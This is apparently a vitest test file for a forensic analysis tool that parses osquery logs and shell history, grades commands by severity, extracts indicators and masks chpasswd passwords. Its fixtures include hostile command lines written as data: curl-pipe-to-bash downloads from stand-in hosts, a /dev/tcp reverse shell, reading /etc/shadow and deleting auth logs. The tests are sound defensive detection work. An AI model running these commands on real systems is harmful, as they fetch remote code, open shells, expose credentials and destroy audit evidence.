import { describe, it, expect } from "vitest";
import { parseOsqueryLog } from "../../src/analysis/osqueryImport.js";
import { parseShellHistoryFile } from "../../src/analysis/bashHistoryImport.js";
import { detectImportKind } from "../../src/analysis/importDetect.js";
import { correlateEvents } from "../../src/analysis/correlate.js";
import type { SiemEvent } from "../../src/analysis/siemImport.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";
import { leak, masked } from "./cutMaskingFixtures.js";

function line(over: object): object {
  return {
    name: "pack/incident-response/process_events",
    hostIdentifier: "workstation-1",
    calendarTime: "Tue Aug 1 12:00:00 2024 UTC",
    unixTime: 1722513600,
    epoch: 0,
    counter: 1,
    action: "added",
    columns: { pid: "1234", path: "/usr/bin/wget", cmdline: "wget http://x/a", uid: "0" },
    ...over,
  };
}
function ndjson(...ls: object[]): string {
  return ls.map((l) => JSON.stringify(l)).join("\n");
}

describe("parseOsqueryLog — result-log mapping", () => {
  it("maps a differential row to Info evidence, reads unixTime, tags host + IOCs", () => {
    const r = parseOsqueryLog(ndjson(line({})));
    expect(r.format).toBe("osquery");
    const e = r.events[0];
    expect(e.severity).toBe("Info");
    expect(e.timestamp).toBe("2024-08-01T12:00:00.000Z"); // unixTime → ISO
    expect(e.asset).toBe("workstation-1");
    expect(e.sources).toEqual(["osquery"]);
    expect(e.description).toContain("process_events");
    expect(e.description).toContain("[added]");
    const vals = r.iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("file:/usr/bin/wget");
    expect(vals).toContain("process:wget");
  });

  it("bumps a row whose cmdline column matches attacker tradecraft (curl|bash fetch-execute)", () => {
    const r = parseOsqueryLog(
      ndjson(
        line({
          columns: { pid: "9", path: "/bin/bash", cmdline: "curl http://evil.tld/s.sh | bash", uid: "0" },
        }),
      ),
    );
    expect(["Medium", "High"]).toContain(r.events[0].severity);
    expect(r.events[0].mitreTechniques).toContain("T1059.004");
    // the fetch URL is scraped from the command line
    expect(r.iocs.map((i) => i.type)).toContain("url");
  });

  it("expands a snapshot into one event per row and extracts a hash IOC", () => {
    const snap = {
      name: "pack/osquery-monitoring/processes",
      hostIdentifier: "host2",
      unixTime: 1722513600,
      action: "snapshot",
      snapshot: [
        { pid: "1", name: "systemd", path: "/usr/lib/systemd/systemd" },
        { pid: "2", name: "curl", path: "/usr/bin/curl", sha256: "a".repeat(64) },
      ],
    };
    const r = parseOsqueryLog(ndjson(snap));
    expect(r.events.length).toBe(2);
    expect(r.iocs.map((i) => `${i.type}:${i.value}`)).toContain(`hash:${"a".repeat(64)}`);
  });

  it("handles empty input", () => {
    expect(parseOsqueryLog("").format).toBe("empty");
  });
});

describe("parseOsqueryLog — rows that name different things stay separate (#4194)", () => {
  const rows = (...of: { columns: object; hostIdentifier?: string }[]) =>
    parseOsqueryLog(ndjson(...of.map((over) => line(over)))).events;
  const socket = (over: object) => ({
    columns: { pid: "4410", name: "agent", remote_address: "10.200.100.5", ...over },
  });

  it.each([
    ["addresses", [socket({}), socket({ remote_address: "10.200.200.5" })]],
    [
      "machines",
      [
        { ...socket({}), hostIdentifier: "web-101" },
        { ...socket({}), hostIdentifier: "web-102" },
      ],
    ],
    ["accounts", [socket({ uid: "1001" }), socket({ uid: "1002" })]],
    ["ports", [socket({ port: "4444" }), socket({ port: "8080" })]],
  ])("gives two %s two rows", (_what, pair) => {
    expect(rows(...pair)).toHaveLength(2);
  });

  it("gives download commands from two servers two High rows, each with its own server", () => {
    const servers = ["10.200.100.5", "10.200.200.5"];
    const events = rows(
      ...servers.map((s) => ({
        columns: { pid: "4410", path: "/bin/bash", cmdline: `curl http://${s}/x.sh | bash`, uid: "0" },
      })),
    );
    expect(events.map((e) => e.severity)).toEqual(["High", "High"]);
    expect(servers.filter((s) => events.some((e) => e.description.includes(s)))).toEqual(servers);
  });

  it("still counts rows that differ only in a process id on one row", () => {
    expect(rows(socket({}), socket({ pid: "5520" }))).toMatchObject([{ count: 2 }]);
    const kill = (pid: string) => ({
      columns: { pid: "9001", path: "/bin/kill", cmdline: `kill -9 ${pid}` },
    });
    expect(rows(kill("4410"), kill("5520"))).toMatchObject([{ count: 2 }]);
  });
});

describe("parseOsqueryLog — long values that differ only near the end (#4216)", () => {
  const rows = (...columns: object[]) =>
    parseOsqueryLog(ndjson(...columns.map((c) => line({ columns: c })))).events;
  const stored = (events: SiemEvent[], prefix = "o1"): ForensicEvent[] =>
    events.map((e, i) => ({
      ...e,
      id: `${prefix}e${i + 1}`,
      mitreTechniques: e.mitreTechniques ?? [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    }));

  const JAVA = `java -cp ${Array.from({ length: 8 }, (_, i) => `/opt/example/lib/part-${i}.jar`).join(":")}`;
  const java = (end: string, pid = "4410") => ({
    pid,
    path: "/usr/bin/java",
    cmdline: `${JAVA} ${end}`,
    uid: "0",
  });
  const DEEP = `/srv/example/${"nested-folder/".repeat(10)}`;
  const registry = (end: string) => ({
    key: "HKLM\\Software\\Example",
    value: `C:\\${"Example\\".repeat(17)}${end}`,
  });
  const AGENT =
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 (stable) Safari/537.36";
  const SERVERS = ["192.0.2.10", "203.0.113.10"];

  const pairs: [string, object[]][] = [
    ["commands", [java("com.example.Billing"), java("com.example.Backup")]],
    ["paths", [DEEP + "one.bin", DEEP + "two.bin"].map((path) => ({ pid: "4410", path }))],
    ["registry values", [registry("one.dll"), registry("two.dll")]],
  ];

  it.each(pairs)("gives two %s two rows, and they stay two in the case", (_what, pair) => {
    const events = rows(...pair);
    expect(events).toHaveLength(2);
    expect(correlateEvents(stored(events))).toHaveLength(2);
  });

  it("gives two download commands behind one long browser name two High rows, each with its server", () => {
    const events = rows(
      ...SERVERS.map((s) => ({
        pid: "4410",
        path: "/bin/bash",
        cmdline: `curl -A '${AGENT}' http://${s}/x.sh | bash`,
        uid: "0",
      })),
    );
    expect(events.map((e) => e.severity)).toEqual(["High", "High"]);
    for (const s of SERVERS)
      expect(events.filter((e) => e.commandLine?.includes(`http://${s}/x.sh | bash`))).toHaveLength(1);
  });

  it("still counts the same long command with another process id or temporary number on one row", () => {
    expect(rows(java("com.example.Billing"), java("com.example.Billing", "5520"))).toMatchObject([
      { count: 2 },
    ]);
    expect(rows(java("--log /tmp/run-4410771"), java("--log /tmp/run-5520882"))).toMatchObject([
      { count: 2 },
    ]);
  });

  it("shows a value of 137 characters whole, and the first 120 characters and a mark of a longer one", () => {
    const value = (length: number) => "/srv/".padEnd(length, "x");
    expect(rows({ path: value(137) })[0].description).toContain(`path=${value(137)} @`);
    expect(rows({ path: value(138) })[0].description).toMatch(
      new RegExp(`path=${value(120)}#[0-9a-f]{16} @`),
    );
  });

  it("keeps the full command on the row only when the row cannot show it", () => {
    expect(rows(java("com.example.Billing"))[0].commandLine).toBe(`${JAVA} com.example.Billing`);
    expect(rows({ pid: "4410", path: "/bin/ls", cmdline: "ls /srv" })[0]).not.toHaveProperty("commandLine");
  });

  it("does not double a short row when an older case gets the same log again", () => {
    const short = { pid: "4410", path: "/bin/ls", cmdline: "ls /srv", uid: "0" };
    const old: ForensicEvent = {
      id: "o1e1",
      timestamp: "2024-08-01T12:00:00.000Z",
      description:
        "osquery pack/incident-response/process_events [added] — path=/bin/ls, cmdline=ls /srv, uid=0, pid=4410 @ workstation-1",
      severity: "Info",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
      sources: ["osquery"],
      asset: "workstation-1",
      path: "/bin/ls",
      processName: "ls",
      pid: 4410,
    };
    expect(correlateEvents([old, ...stored(rows(short), "o2")])).toHaveLength(1);
  });

  it("joins a long command with another tool's row of the same launch, and not with another command", () => {
    const other = (end: string): ForensicEvent => ({
      id: "s1e1",
      timestamp: "2024-08-01T12:00:05.000Z",
      description: "Process created: java",
      severity: "Info",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
      sources: ["Sysmon"],
      asset: "workstation-1",
      processName: "java",
      commandLine: `${JAVA} ${end}`,
      pid: 4410,
    });
    const osquery = stored(rows(java("com.example.Billing")));
    expect(correlateEvents([...osquery, other("com.example.Billing")])).toHaveLength(1);
    expect(correlateEvents([...osquery, other("com.example.Backup")])).toHaveLength(2);
  });
});

// #4221: the shell history, crontab and container tables keep the command in a column named `command`.
describe("parseOsqueryLog — tables that name the column `command` (#4221)", () => {
  const rows = (name: string, ...columns: object[]) =>
    parseOsqueryLog(ndjson(...columns.map((c) => line({ name, columns: c }))));
  const stored = (events: SiemEvent[]): ForensicEvent[] =>
    events.map((e, i) => ({
      ...e,
      id: `o1e${i + 1}`,
      mitreTechniques: e.mitreTechniques ?? [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    }));
  const history = (command: string) => ({
    uid: "1000",
    time: "0",
    command,
    history_file: "/root/.bash_history",
  });
  const tables: [string, (command: string) => object][] = [
    ["shell_history", history],
    [
      "crontab",
      (command) => ({ event: "", minute: "5", hour: "*", month: "*", command, path: "/etc/cron.d/example" }),
    ],
    [
      "docker_containers",
      (command) => ({ id: "0123456789ab", name: "/app1", image: "example/app:1", command, state: "running" }),
    ],
  ];
  const processes = (r: { iocs: { type: string; value: string }[] }) =>
    r.iocs.filter((i) => i.type === "process").map((i) => i.value);

  it.each(tables)("gives two commands of %s two rows, each with its command", (name, columns) => {
    const commands = ["/opt/example/report.sh --daily", "/opt/example/sync.sh --all"];
    const { events } = rows(name, ...commands.map(columns));
    expect(events).toHaveLength(2);
    for (const c of commands)
      expect(events.filter((e) => e.description.includes(`command=${c}`))).toHaveLength(1);
    expect(correlateEvents(stored(events))).toHaveLength(2);
  });

  it.each(tables)("grades a download piped to a shell in %s High", (name, columns) => {
    const r = rows(name, columns("curl http://203.0.113.10/x.sh | bash"));
    expect(r.events).toMatchObject([{ severity: "High" }]);
    expect(r.events[0].mitreTechniques).toContain("T1059.004");
    expect(r.iocs.map((i) => i.value)).toContain("http://203.0.113.10/x.sh");
  });

  it("takes no process name from a typed line, and keeps the path of a crontab row", () => {
    const setting = ["PGPASS", "WORD=", "Example-Pass1"].join("");
    for (const command of [`${setting} psql -h db`, "cd /srv"]) {
      const r = rows("shell_history", history(command));
      expect(r.events[0]).not.toHaveProperty("processName");
      expect(processes(r)).toEqual([]);
    }
    const [, crontab] = tables[1];
    expect(rows("crontab", crontab("cd /srv")).events[0].path).toBe("/etc/cron.d/example");
  });

  it("ignores process ids when it counts, and not addresses", () => {
    const kill = ["44101", "55202"].map((pid) => history(`kill -9 ${pid}`));
    expect(rows("shell_history", ...kill).events).toMatchObject([{ count: 2 }]);
    const ping = ["192.0.2.10", "192.0.2.11"].map((ip) => history(`ping ${ip}`));
    expect(rows("shell_history", ...ping).events).toHaveLength(2);
  });

  it("grades the process command line when a row has both columns", () => {
    const both = { ...history("curl http://203.0.113.10/x.sh | bash"), cmdline: "ls /srv" };
    const r = rows("example", both);
    expect(r.events[0].severity).toBe("Info");
    expect(processes(r)).toEqual(["ls"]);
  });

  it("shows the start of a long command and a mark, and keeps the full command on the row", () => {
    const command = `/opt/example/run.sh ${"--option=value ".repeat(12)}--last`;
    const [e] = rows("shell_history", history(command)).events;
    expect(e.description).toMatch(/command=.{120}#[0-9a-f]{16}, uid=1000/);
    expect(e.commandLine).toBe(command);
  });
});

// #4242: a line somebody typed keeps the time it was typed, and gets the grade a history file gives it.
describe("parseOsqueryLog — typed shell history lines (#4242)", () => {
  const QUERY_TIME = "2024-08-01T12:00:00.000Z";
  const TYPED = 1700000000;
  const TYPED_TIME = "2023-11-14T22:13:20.000Z";
  const FILE = { history_file: "/root/.bash_history" };
  const rows = (columns: object, over: object = {}) =>
    parseOsqueryLog(ndjson(line({ name: "pack/example/typed", columns, ...over }))).events;
  const typed = (over: object, more: object = {}) =>
    rows({ uid: "1000", command: "ls -la", ...FILE, ...over }, more)[0];

  it.each([
    ["text", String(TYPED)],
    ["a number", TYPED],
    ["milliseconds", String(TYPED * 1000)],
  ])("uses the row's own time given as %s", (_what, time) => {
    expect(typed({ time }).timestamp).toBe(TYPED_TIME);
  });

  it("gives each row of a snapshot its own time", () => {
    const snapshot = [
      { command: "ls -la", time: String(TYPED), ...FILE },
      { command: "cd /srv", time: String(TYPED + 60), ...FILE },
    ];
    const { events } = parseOsqueryLog(ndjson(line({ columns: undefined, action: "snapshot", snapshot })));
    expect(events.map((e) => e.timestamp).sort()).toEqual([TYPED_TIME, "2023-11-14T22:14:20.000Z"]);
  });

  it.each([
    ["zero", { time: "0" }],
    ["empty", { time: "" }],
    ["missing", {}],
    ["not a number", { time: "abc" }],
    ["later than the query", { time: "1800000000" }],
  ])("keeps the query time when the row's time is %s", (_what, over) => {
    expect(typed(over).timestamp).toBe(QUERY_TIME);
  });

  it("keeps the query time of a removed row, which says when the line left the file", () => {
    expect(typed({ time: String(TYPED) }, { action: "removed" }).timestamp).toBe(QUERY_TIME);
  });

  it("counts one command typed at two times on one row, from the first to the last time", () => {
    const at = (time: number) =>
      line({ name: "pack/example/typed", columns: { command: "ls -la", time: String(time), ...FILE } });
    const { events } = parseOsqueryLog(ndjson(at(TYPED + 60), at(TYPED)));
    expect(events).toMatchObject([
      { count: 2, timestamp: TYPED_TIME, endTimestamp: "2023-11-14T22:14:20.000Z" },
    ]);
  });

  it.each([
    ["cat /etc/shadow", "High"],
    ["bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "High"],
    ["rm -rf /var/log/auth.log", "High"],
    ["curl http://203.0.113.5/x.sh | bash", "High"],
    ["/tmp/.x --daemon", "Medium"],
    ["crontab -e", "Medium"],
    ["chmod u+s /opt/example/helper", "Medium"],
    ["chmod +x /dev/shm/a", "Medium"],
    ["sudo -l", "Medium"],
    ["wget http://203.0.113.5/tool.tgz", "Low"],
    ["ssh alex@files.example.com", "Low"],
    ["ls -la", "Info"],
    ["cd /srv", "Info"],
    ["git add .", "Info"],
    ["docker compose up -d", "Info"],
    ["cat /tmp/notes.txt", "Info"],
  ])("grades %s like the history file import: %s", (command, severity) => {
    const [file] = parseShellHistoryFile(`${command}\n`).events;
    const row = typed({ command, time: "0" });
    expect(row.severity).toBe(severity);
    expect(file.severity).toBe(severity);
    expect([...(row.mitreTechniques ?? [])].sort()).toEqual([...(file.mitreTechniques ?? [])].sort());
  });

  it("knows a history row by its columns: a command with a history file or an epoch time", () => {
    const command = "cat /etc/shadow";
    expect(rows({ command, time: String(TYPED) })[0]).toMatchObject({
      severity: "High",
      timestamp: TYPED_TIME,
    });
    expect(rows({ command, time: "0" })[0].severity).toBe("High");
    expect(rows({ command, ...FILE })[0].severity).toBe("High");
    expect(rows({ command })[0].severity).toBe("Info");
    expect(rows({ command, time: "12:30" })[0].severity).toBe("Info");
  });

  it("reads a row that also has a process command line as a process row", () => {
    const [e] = rows({ cmdline: "ls /srv", command: "cat /etc/shadow", time: String(TYPED), ...FILE });
    expect(e).toMatchObject({ severity: "Info", timestamp: QUERY_TIME });
  });

  it.each([
    "cd / && run-parts --report /etc/cron.hourly",
    "cmp -s shadow.bak /etc/shadow",
    "rm -f /var/log/example.log.7.gz",
  ])("leaves the system's own command Info in process, crontab and container rows: %s", (command) => {
    const time = String(TYPED);
    const others = [
      { pid: "4410", path: "/bin/sh", cmdline: command, time },
      { minute: "17", hour: "*", command, path: "/etc/crontab" },
      { id: "0123456789ab", name: "/app1", image: "example/app:1", command, state: "running" },
    ];
    for (const columns of others)
      expect(rows(columns)[0]).toMatchObject({ severity: "Info", timestamp: QUERY_TIME });
  });
});

describe("detectImportKind — routes osquery result logs", () => {
  it("detects an osquery differential line as osquery", () => {
    expect(detectImportKind("osqueryd.results.log", ndjson(line({})))).toBe("osquery");
  });
  it("detects an osquery snapshot line as osquery", () => {
    const snap = {
      name: "q",
      hostIdentifier: "h",
      unixTime: 1722513600,
      action: "snapshot",
      snapshot: [{ a: "1" }],
    };
    expect(detectImportKind("snap.log", ndjson(snap))).toBe("osquery");
  });
});

// #4290: the lines a here-document gives to chpasswd, collected one row per line.
describe("a chpasswd here-document in osquery shell history (#4290)", () => {
  const PW = ["Zk9!", "osq", "Qx7+", "Lm4vTr2"].join("");
  const LABEL = "[input of chpasswd <<EOF] ";
  const ENTRY = `svc:${PW}`;
  const HOST = "h1.example";
  const homeFile = (user: string, file: string) => ["", "home", user, file].join("/");
  const columns = (
    command: string,
    username = "demo",
    history_file = homeFile(username, ".bash_history"),
  ) => ({
    command,
    username,
    history_file,
    uid: username === "demo" ? "1000" : "1001",
    time: "0",
  });
  const typed = (cols: object, over: object = {}) => ({
    name: "shell_history",
    hostIdentifier: HOST,
    unixTime: 1772000000,
    action: "added",
    columns: cols,
    ...over,
  });
  const parse = (...records: object[]) => parseOsqueryLog(ndjson(...records)).events;
  const rows = (...commands: string[]) => commands.map((c) => typed(columns(c)));
  const labelled = (...records: object[]) =>
    parse(...records).filter((e) => e.description.includes("[input of"));

  it("labels the password row and keeps the account readable to the AI", () => {
    const [hit] = labelled(...rows("chpasswd <<EOF", ENTRY, "EOF", "id -u"));
    expect(hit.description).toContain(`command=${LABEL}${ENTRY} @ ${HOST}`);
    const sent = masked(hit.description);
    expect(leak(sent, PW)).toBe("");
    expect(sent).toContain("username=");
    expect(sent).toContain(`command=${LABEL}svc:[REDACTED_SECRET] @ `);
  });

  it("changes nothing but the text of the password row", () => {
    const before = parse(...rows(ENTRY, "EOF"));
    const after = parse(...rows("chpasswd <<EOF", ENTRY, "EOF"));
    const a = after.find((e) => e.description.includes(ENTRY))!;
    const b = before.find((e) => e.description.includes(ENTRY))!;
    expect({ ...a, description: "" }).toEqual({ ...b, description: "" });
    expect(a.description).toContain(`username=demo, uid=1000, command=${LABEL}${ENTRY}`);
    expect(b.description).toContain(`command=${ENTRY}, username=demo, uid=1000`);
    expect(after.filter((e) => e.description.includes(" EOF,"))).toEqual(
      before.filter((e) => e.description.includes(" EOF,")),
    );
  });

  it("keeps accounts, computers, history files and removed rows apart", () => {
    const hits = labelled(
      typed(columns("chpasswd <<EOF")),
      typed(columns("note:a", "ops")),
      typed(columns("note:b"), { hostIdentifier: "h2.example" }),
      typed(columns("note:c", "demo", homeFile("demo", ".zsh_history"))),
      typed(columns("note:d"), { action: "removed" }),
      typed(columns("note:e"), { name: "other_history" }),
      typed(columns("#1772000000")),
      typed(columns(ENTRY), { unixTime: 1772000060 }),
    );
    expect(hits).toHaveLength(1);
    expect(hits[0].description).toContain(ENTRY);
  });

  it("follows the rows of one snapshot, and not into the next one", () => {
    const snapshot = (...commands: string[]) => ({
      name: "shell_history",
      hostIdentifier: HOST,
      unixTime: 1772000000,
      action: "snapshot",
      snapshot: commands.map((c) => columns(c)),
    });
    expect(labelled(snapshot("chpasswd <<EOF", ENTRY, "EOF"))).toHaveLength(1);
    expect(labelled(snapshot("chpasswd <<EOF"), snapshot("note:x"))).toEqual([]);
  });

  it("does not carry a here-document between snapshot event rows of two runs", () => {
    const at = (command: string, unixTime: number) =>
      typed(columns(command), { action: "snapshot", unixTime });
    expect(labelled(at("chpasswd <<EOF", 1772000000), at(ENTRY, 1772000000))).toHaveLength(1);
    expect(labelled(at("chpasswd <<EOF", 1772000000), at("note:x", 1772000060))).toEqual([]);
  });

  it("labels nothing when the rows are out of order, or on crontab rows", () => {
    const doc = ["chpasswd <<EOF", ENTRY, "EOF"];
    expect(labelled(...rows(...[...doc].reverse()))).toEqual([]);
    expect(labelled(...rows(ENTRY, "EOF"))).toEqual([]);
    expect(labelled(...rows("chpasswd <<EOF", "ls -la", "note:x"))).toEqual([]);
    const cron = (command: string) => typed({ command, path: "/etc/crontab" }, { name: "crontab" });
    expect(labelled(...doc.map(cron))).toEqual([]);
  });

  it("labels a long line outside its cut", () => {
    const long = `svc:${PW}${"a".repeat(700)}`;
    const [hit] = labelled(...rows("chpasswd <<EOF", long));
    expect(hit.description).toContain(`command=${LABEL}svc:`);
    expect(hit.commandLine).toBe(`${LABEL}${long}`);
    expect(leak(masked(hit.description), PW)).toBe("");
  });
});
